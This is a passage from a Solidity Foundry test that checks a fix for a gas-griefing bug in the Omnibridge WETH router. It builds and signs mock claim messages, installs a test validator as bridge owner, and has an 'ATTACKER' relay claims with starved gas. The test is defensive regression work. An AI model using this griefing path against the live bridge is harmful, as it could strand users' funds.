     * @dev Asserts the two halves of the AutoGasLimit outcome: a constrained transaction budget
     *      fails cleanly with nothing stranded, and an unconstrained one delivers in full.
     */
    function _assertAutoGasLimitRevertsOrDelivers() internal {
        bytes memory callData = abi.encodeWithSignature(
            "safeExecuteSignaturesWithAutoGasLimit(bytes,bytes)", messageData, messageSignatures
        );

        // Below the threshold: the whole transaction fails, nothing settles anywhere.
        uint256 snapshotId = vm.snapshot();
        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);
        (bool success,) = AMB.call{gas: AUTO_STARVED_TX_GAS}(callData);
        assertFalse(success, "starved auto-gas relay should fail outright");
        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore, "no WETH should leave the bridge");
        assertEq(IERC20Balance(WETH).balanceOf(WETH_ROUTER), 0, "nothing stranded in the router");
        assertEq(recipient.balance, 0, "recipient must not get ETH");
        vm.revertTo(snapshotId);

        // With a normal budget: the claim completes and the router unwraps to the recipient.
        bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);
        vm.prank(ATTACKER);
        IForeignAMB(AMB).safeExecuteSignaturesWithAutoGasLimit(messageData, messageSignatures);

        assertEq(
            IERC20Balance(WETH).balanceOf(OMNIBRIDGE),
            bridgeWethBefore - WETH_AMOUNT,
            "bridge should have released WETH"
        );
        assertEq(IERC20Balance(WETH).balanceOf(WETH_ROUTER), 0, "router should have unwrapped everything");
        assertEq(recipient.balance, WETH_AMOUNT, "recipient should receive the unwrapped ETH");
    }

    /// @dev Upgrades the ForeignOmnibridge proxy to the locally built implementation.
    function _upgradeToFixedImplementation() internal {
        EternalStorageProxy proxy = EternalStorageProxy(payable(OMNIBRIDGE));
        uint256 nextVersion = proxy.version() + 1;
        vm.prank(BRIDGE_OWNER);
        proxy.upgradeTo(nextVersion, address(newForeignOmnibridgeImpl));
    }

    /**
     * @dev Builds the AMB message for a WETH claim routed through WETHOmnibridgeRouter, which is
     *      the griefable path: the recipient is the router, and the real recipient is the 20-byte
     *      payload the router reads in onTokenBridged before unwrapping. BasicOmnibridge invokes
     *      that callback with a bare `.call` whose result is ignored (BasicOmnibridge.sol:470),
     *      so if it runs out of gas the claim still succeeds and WETH is left in the router.
     */
    function _createMockWETHClaimMessage(bytes32 mesgId) public view returns (bytes memory) {
        return _createMockWETHClaimMessage(mesgId, 1000000);
    }

    /// @dev Same, with an explicit header gasLimit — the value plain executeSignatures honours.
    function _createMockWETHClaimMessage(bytes32 mesgId, uint32 headerGasLimit) public view returns (bytes memory) {
        return _createClaimMessage(mesgId, WETH_ROUTER, abi.encodePacked(recipient), headerGasLimit);
    }

    /// @dev WETH claim to any recipient `_to`, with `_payload` passed to its onTokenBridged callback.
    function _createClaimMessage(bytes32 mesgId, address _to, bytes memory _payload, uint32 headerGasLimit)
        public
        pure
        returns (bytes memory)
    {
        bytes memory data = abi.encodeWithSignature(
            "handleNativeTokensAndCall(address,address,uint256,bytes)", WETH, _to, WETH_AMOUNT, _payload
        );

        // AMB ArbitraryMessage envelope: 32 messageId | 20 sender | 20 executor | 4 gasLimit
        // | 1 srcChainIdLen | 1 dstChainIdLen | 1 dataType | srcChainId | dstChainId | data.
        // The header gasLimit is ignored by safeExecuteSignaturesWithGasLimit (it passes _gas
        // instead) but is used by plain executeSignatures.
        return abi.encodePacked(
            mesgId,
            HOME_OMNIBRIDGE,
            OMNIBRIDGE,
            headerGasLimit,
            uint8(1),
            uint8(1),
            uint8(0),
            uint8(100), // source chain id: Gnosis Chain
            uint8(1), // destination chain id: Ethereum
            data
        );
    }

    function _createMockBridgeValidator() public returns (address) {
        (address validator, uint256 privateKey) = makeAddrAndKey("mockBridgeValidator");
        bridgeValidatorPrivateKey = privateKey;

        vm.startPrank(BRIDGE_OWNER);
        IBridgeValidators(VALIDATOR_CONTRACT).addValidator(validator);
        IBridgeValidators(VALIDATOR_CONTRACT).setRequiredSignatures(1);
        vm.stopPrank();

        return validator;
    }

    /**
     * @dev Signs the digest the AMB recovers against: Message.hashMessage(_message, true) ==
     *      keccak256("\x19Ethereum Signed Message:\n" || decimalAsciiLength || message).
     *      Blob layout is [uint8 count][count v bytes][count*32 r][count*32 s].
     */
    function _signMessage(bytes memory _message) internal returns (bytes memory) {
        bytes32 digest =
            keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n", vm.toString(_message.length), _message));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(bridgeValidatorPrivateKey, digest);
        return abi.encodePacked(uint8(1), v, r, s);
    }
}
